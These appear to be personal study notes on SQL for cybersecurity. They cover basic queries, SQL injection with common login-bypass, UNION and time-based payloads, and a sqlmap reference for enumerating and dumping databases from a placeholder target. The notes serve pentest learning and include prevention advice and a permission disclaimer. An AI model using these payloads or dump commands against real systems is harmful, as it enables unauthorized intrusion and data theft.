# 🗄️ SQL Notes for Cybersecurity

## 📌 What is SQL?
SQL (Structured Query Language) is used to communicate with databases. It allows you to store, retrieve, modify, and delete data.

In cybersecurity:
- Web applications rely heavily on databases
- Attackers target SQL queries using vulnerabilities like SQL Injection

---

## 🏗️ Types of Databases
- Relational Databases (RDBMS)
  - MySQL
  - PostgreSQL
  - SQLite
  - Microsoft SQL Server

---

## 📊 Database Structure

### Table Example
| id | username | password |
|----|----------|----------|
| 1  | admin    | 1234     |

### Key Terms
- Row → A single record  
- Column → A field in the table  
- Primary Key → Unique identifier  
- Foreign Key → Connects tables  

---

## 🔑 Basic SQL Commands

### SELECT (Read Data)
```sql
SELECT * FROM users;
SELECT username, password FROM users;
```

---

### WHERE (Filter Data)
```sql
SELECT * FROM users WHERE username = 'admin';
SELECT * FROM users WHERE id > 5;
```

---

### INSERT (Add Data)
```sql
INSERT INTO users (username, password)
VALUES ('hacker', 'pass123');
```

---

### UPDATE (Modify Data)
```sql
UPDATE users
SET password = 'newpass'
WHERE username = 'admin';
```

---

### DELETE (Remove Data)
```sql
DELETE FROM users WHERE id = 1;
```

---

## 🔍 Advanced SQL

### AND / OR
```sql
SELECT * FROM users WHERE username='admin' AND password='1234';
```

---

### LIKE (Pattern Matching)
```sql
SELECT * FROM users WHERE username LIKE 'a%';
```

---

### ORDER BY
```sql
SELECT * FROM users ORDER BY username ASC;
```

---

### LIMIT
```sql
SELECT * FROM users LIMIT 5;
```

---

## 🔗 JOINS

### INNER JOIN
```sql
SELECT users.username, orders.product
FROM users
INNER JOIN orders
ON users.id = orders.user_id;
```

---

## 📦 Database & Table Statements

### Show Databases
```sql
SHOW DATABASES;
```

### Use Database
```sql
USE database_name;
```

### Create Database
```sql
CREATE DATABASE testdb;
```

### Drop Database
```sql
DROP DATABASE testdb;
```

---

### Show Tables
```sql
SHOW TABLES;
```

### Create Table
```sql
CREATE TABLE users (
    id INT PRIMARY KEY AUTO_INCREMENT,
    username VARCHAR(50),
    password VARCHAR(50)
);
```

### Describe Table
```sql
DESCRIBE users;
```

### Alter Table
```sql
ALTER TABLE users ADD email VARCHAR(100);
ALTER TABLE users DROP email;
```

### Drop Table
```sql
DROP TABLE users;
```

---

## 🔄 CRUD Operations

### CREATE
```sql
INSERT INTO users (username, password)
VALUES ('admin', 'admin123');
```

### READ
```sql
SELECT * FROM users;
```

### UPDATE
```sql
UPDATE users SET password='newpassword' WHERE username='admin';
```

### DELETE
```sql
DELETE FROM users WHERE username='admin';
```

---

## 📊 Clauses

### WHERE
```sql
SELECT * FROM users WHERE id = 1;
```

### ORDER BY
```sql
SELECT * FROM users ORDER BY id DESC;
```

### LIMIT
```sql
SELECT * FROM users LIMIT 5;
```

### GROUP BY
```sql
SELECT username, COUNT(*) FROM users GROUP BY username;
```

### HAVING
```sql
SELECT username, COUNT(*) 
FROM users 
GROUP BY username 
HAVING COUNT(*) > 1;
```

---

## ⚙️ Operators

### Comparison
```sql
SELECT * FROM users WHERE id = 1;
SELECT * FROM users WHERE id != 1;
SELECT * FROM users WHERE id > 2;
SELECT * FROM users WHERE id < 5;
```

### Logical
```sql
SELECT * FROM users WHERE username='admin' AND password='1234';
SELECT * FROM users WHERE username='admin' OR username='user';
SELECT * FROM users WHERE NOT username='guest';
```

### LIKE
```sql
SELECT * FROM users WHERE username LIKE 'a%';
```

### IN
```sql
SELECT * FROM users WHERE id IN (1,2,3);
```

### BETWEEN
```sql
SELECT * FROM users WHERE id BETWEEN 1 AND 5;
```

---

## 🧮 Functions

### COUNT
```sql
SELECT COUNT(*) FROM users;
```

### SUM
```sql
SELECT SUM(id) FROM users;
```

### AVG
```sql
SELECT AVG(id) FROM users;
```

### MIN / MAX
```sql
SELECT MIN(id) FROM users;
SELECT MAX(id) FROM users;
```

### LENGTH
```sql
SELECT LENGTH(username) FROM users;
```

### CONCAT
```sql
SELECT CONCAT(username, '-', password) FROM users;
```

### NOW
```sql
SELECT NOW();
```

---

## 🛡️ SQL in Cybersecurity

Databases often store sensitive data:
- Usernames  
- Passwords  
- Emails  
- Payment information  

This makes them a major target for attackers.

---

## ⚠️ SQL Injection (SQLi)

### What is SQL Injection?
A vulnerability where attackers manipulate SQL queries to bypass authentication or extract data.

---

### Vulnerable Query
```sql
SELECT * FROM users
WHERE username = 'admin' AND password = '1234';
```

---

### Injection Example
```
' OR 1=1 --
```

➡️ Always true → Login bypass

---

## 🧪 Types of SQL Injection

- Error-Based  
- Union-Based  
- Blind  
- Time-Based  

Example:
```sql
SELECT * FROM users WHERE id=1 AND SLEEP(5);
```

---

## 🔐 Preventing SQL Injection

### Prepared Statements
```sql
SELECT * FROM users WHERE username = ?;
```

### Other Measures
- Input validation  
- Use ORM  
- Least privilege access  

---

## 🧠 Useful for Pentesting

```sql
SHOW TABLES;
DESCRIBE users;
SELECT database();
```

---

## 🔎 Common Payloads
```
' OR 1=1 --
' UNION SELECT null, null --
admin' #
```

---

## 🛠️ Tools Used in SQL Testing

- sqlmap → Automated SQL Injection testing  
- Burp Suite → Intercepting and modifying requests  
- OWASP ZAP → Web vulnerability scanning  

---

## 🧠 Why SQL Matters in Cybersecurity

Understanding SQL helps identify vulnerable queries, exploit weaknesses, and build secure applications.

---

---

# 🤖 SQLMap – Automated SQL Injection Tool

SQLMap is an open-source tool used to **detect and exploit SQL Injection vulnerabilities automatically**. It is widely used in penetration testing to extract data from vulnerable databases.

---

## ⚙️ Basic Usage

```bash
sqlmap -u "http://target.com/page.php?id=1"
```

👉 Tests the URL for SQL Injection vulnerabilities.

---

## 🎯 Common Commands

### Test a URL
```bash
sqlmap -u "http://target.com/page.php?id=1"
```

---

### List Databases
```bash
sqlmap -u "http://target.com/page.php?id=1" --dbs
```

---

### Select Database
```bash
sqlmap -u "http://target.com/page.php?id=1" -D dbname --tables
```

---

### List Tables
```bash
sqlmap -u "http://target.com/page.php?id=1" -D dbname --tables
```

---

### List Columns
```bash
sqlmap -u "http://target.com/page.php?id=1" -D dbname -T users --columns
```

---

### Dump Data
```bash
sqlmap -u "http://target.com/page.php?id=1" -D dbname -T users --dump
```

---

## 🔐 Authentication (Login Bypass Testing)

```bash
sqlmap -u "http://target.com/login" \
--data="username=admin&password=test" \
--method=POST
```

---

## 🍪 Using Cookies (Authenticated Testing)

```bash
sqlmap -u "http://target.com/dashboard" \
--cookie="PHPSESSID=abcd1234"
```

---

## 📡 Using Proxy (Burp Suite)

```bash
sqlmap -u "http://target.com/page.php?id=1" \
--proxy="http://127.0.0.1:8080"
```

---

## ⚡ Batch Mode (No Prompts)

```bash
sqlmap -u "http://target.com/page.php?id=1" --batch
```

---

## 🔎 Risk and Level

```bash
sqlmap -u "http://target.com/page.php?id=1" --level=5 --risk=3
```

- Level → Depth of testing (1–5)
- Risk → Aggressiveness (1–3)

---

## 🧠 Advanced Usage

### Identify Current Database
```bash
sqlmap -u "http://target.com/page.php?id=1" --current-db
```

---

### Identify Current User
```bash
sqlmap -u "http://target.com/page.php?id=1" --current-user
```

---

### Get DBMS Banner
```bash
sqlmap -u "http://target.com/page.php?id=1" --banner
```

---

### Dump All Data
```bash
sqlmap -u "http://target.com/page.php?id=1" --dump-all
```

---

## 🧪 Common Workflow

1. Test target:
```bash
sqlmap -u "URL"
```

2. Enumerate databases:
```bash
--dbs
```

3. Select database:
```bash
-D dbname --tables
```

4. Extract data:
```bash
-T users --dump
```

---

## ⚠️ Important Notes

- Always verify before running aggressive scans
- Avoid high risk levels on unstable targets
- Understand manual SQLi before relying on automation

---

## 🧠 Pro Tips

- Start with default scan, then increase `--level` and `--risk`
- Use cookies for authenticated areas
- Combine with Burp Suite for better control
- Read output carefully — don’t blindly trust automation

---

## ⚠️ Disclaimer

SQLMap should only be used on systems you own or have explicit permission to test.

---